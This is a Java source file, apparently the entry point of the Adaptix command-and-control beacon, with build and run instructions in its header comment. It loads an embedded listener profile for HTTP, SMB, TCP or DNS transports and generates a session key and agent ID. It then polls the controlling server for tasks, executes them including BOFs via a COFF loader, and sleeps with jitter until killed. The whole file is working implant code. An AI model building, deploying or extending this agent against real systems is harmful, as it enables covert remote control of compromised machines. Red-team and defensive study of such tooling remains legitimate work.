import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.util.Random;

/**
 * AdaptixAgent.java - entry point of the Java beacon.
 *
 * Mirrors src_beacon/beacon/MainAgent.cpp: build the beat, hand it to the
 * connector, then run the beacon loop (send output, parse tasks, drain the
 * pending work, sleep with jitter) until the agent is terminated or the kill
 * date passes.
 *
 * Build:
 *   javac --release 11 -g:none -d out src_java/*.java
 *   jar --create --file agent.jar --main-class AdaptixAgent -C out .
 * The profile travels as the jar resource "adaptix.dat":
 *   line 1 = listener name (http | bind_smb | bind_tcp | dns)
 *   line 2 = profile as "\xNN" escapes (the -DPROFILE string of the C agent)
 *   line 3 = agent watermark of the extender (config.yaml -> agent_watermark)
 *
 * Run:
 *   java -jar agent.jar
 *   java --enable-preview --add-modules java.lang.foreign -jar agent.jar   (JDK 17/18)
 */
public final class AdaptixAgent {

	private AdaptixAgent() {}

	public static void main(String[] args) throws Throwable {
		// the SESSION header of the http profile is not on the HttpURLConnection allowlist
		System.setProperty("sun.net.http.allowRestrictedHeaders", "true");

		String name = null;
		String escaped = null;
		String watermark = null;

		try (InputStream is = AdaptixAgent.class.getResourceAsStream("/adaptix.dat")) {
			if (is != null) {
				ByteArrayOutputStream bos = new ByteArrayOutputStream();
				byte[] tmp = new byte[4096];
				int n;
				while ((n = is.read(tmp)) > 0) bos.write(tmp, 0, n);
				String[] lines = new String(bos.toByteArray(), java.nio.charset.StandardCharsets.UTF_8).split("\n");
				if (lines.length > 0) name = trim(lines[0]);
				if (lines.length > 1) escaped = trim(lines[1]);
				if (lines.length > 2) watermark = trim(lines[2]);
			}
		} catch (Exception ignored) {}

		// literals substituted into this source by the Makefile win over the resource
		name = pick(name, LITERAL_PROTOCOL);
		escaped = pick(escaped, LITERAL_PROFILE);

		// and the command line wins over both
		if (args.length >= 2) {
			if (args[0] != null && args[0].length() > 0) name = args[0];
			if (args[1] != null && args[1].length() > 0) escaped = args[1];
		}
		// 3rd argument: "-v" traces the COFF loader on stdout
		if (args.length >= 3 && args[2] != null && args[2].startsWith("-v")) Pic.dbgOn = true;

		if (escaped == null) {
			System.out.println("[!] no profile: pass it as the 2nd argument or ship adaptix.dat");
			return;
		}

		// the extender watermark comes from the resource, the compiled value is the fallback
		Profile.setWatermark(watermark);

		int hint = protocolOf(name);
		Profile profile = Profile.fromEscaped(escaped, hint);
		if (profile.protocol() == Transport.DNS && hint == 0) profile = Profile.fromEscaped(escaped, Transport.DNS);

		Random rnd = new Random();
		byte[] sessionKey = new byte[16];
		rnd.nextBytes(sessionKey);
		long agentId = rnd.nextInt() & 0xFFFFFFFFL;

		Transport transport = new Transport(profile, profile.protocol(), sessionKey);
		transport.setBeat(Agent.buildBeat(profile, sessionKey, agentId));

		Packer out = new Packer();
		out.put32(0);
		Commands cmd = new Commands(out, profile);

		while (cmd.isActive()) {
			byte[] body = null;
			if (out.size() > 4) {
				out.set32(0, out.size());
				body = out.toByteArray();
			}

			byte[] recv = transport.exchange(body);
			if (body != null) {
				out.clear();
				out.put32(0);
			}
			cmd.processTasks(recv);
			cmd.processPending();

			if (!cmd.isActive()) break;

			boolean hasOutput = out.size() >= 8
					|| body != null && profile.protocol() != Transport.HTTP && profile.protocol() != Transport.DNS
					|| cmd.hasPending();
			if (hasOutput) continue;

			int worktime = Agent.workingSleep(cmd.workingTime);
			long ms = Agent.sleepMillis(worktime, cmd.sleepDelay, cmd.jitterDelay, rnd);
			if (ms > 0) {
				// sliced, so BeaconWakeup() from an async BOF cuts the wait short
				long seq = Pic.wakeSeq;
				long deadline = System.currentTimeMillis() + ms;
				try {
					while (System.currentTimeMillis() < deadline) {
						Thread.sleep(Math.min(deadline - System.currentTimeMillis(), 40L));
						if (Pic.wakeSeq != seq) break;
					}
				} catch (InterruptedException e) {
					Thread.currentThread().interrupt();
					break;
				}
			}
		}

		// Commander::Exit() plus the last exchange, like the C agent
		if (!cmd.isActive()) {
			cmd.exit();
			if (out.size() > 4) {
				out.set32(0, out.size());
				transport.exchange(out.toByteArray());
			}
		}
		transport.close();
	}

	/// helpers

	private static String pick(String value, String literal) {
		if (value != null && value.length() > 0) return value;
		if (literal != null && literal.length() > 0 && !literal.startsWith("__")) return literal;
		return value;
	}

	/** the listener names accepted by PluginAgent.BuildPayload */
	private static int protocolOf(String name) {
		if (name == null) return 0;
		if (name.equalsIgnoreCase("http")) return Transport.HTTP;
		if (name.equalsIgnoreCase("bind_smb") || name.equalsIgnoreCase("smb")) return Transport.SMB;
		if (name.equalsIgnoreCase("bind_tcp") || name.equalsIgnoreCase("tcp")) return Transport.TCP;
		if (name.equalsIgnoreCase("dns")) return Transport.DNS;
		return 0;
	}

	private static String trim(String s) {
		if (s == null) return null;
		int end = s.length();
		while (end > 0 && (s.charAt(end - 1) == '\r' || s.charAt(end - 1) == '\n' || s.charAt(end - 1) == ' ')) end--;
		int beg = 0;
		while (beg < end && s.charAt(beg) == ' ') beg++;
		return s.substring(beg, end);
	}

	// substituted by the Makefile when the jar is built; left as-is otherwise
	private static final String LITERAL_PROTOCOL = "__ADAPTIX_PROTOCOL__";
	private static final String LITERAL_PROFILE = "__ADAPTIX_PROFILE__";
}
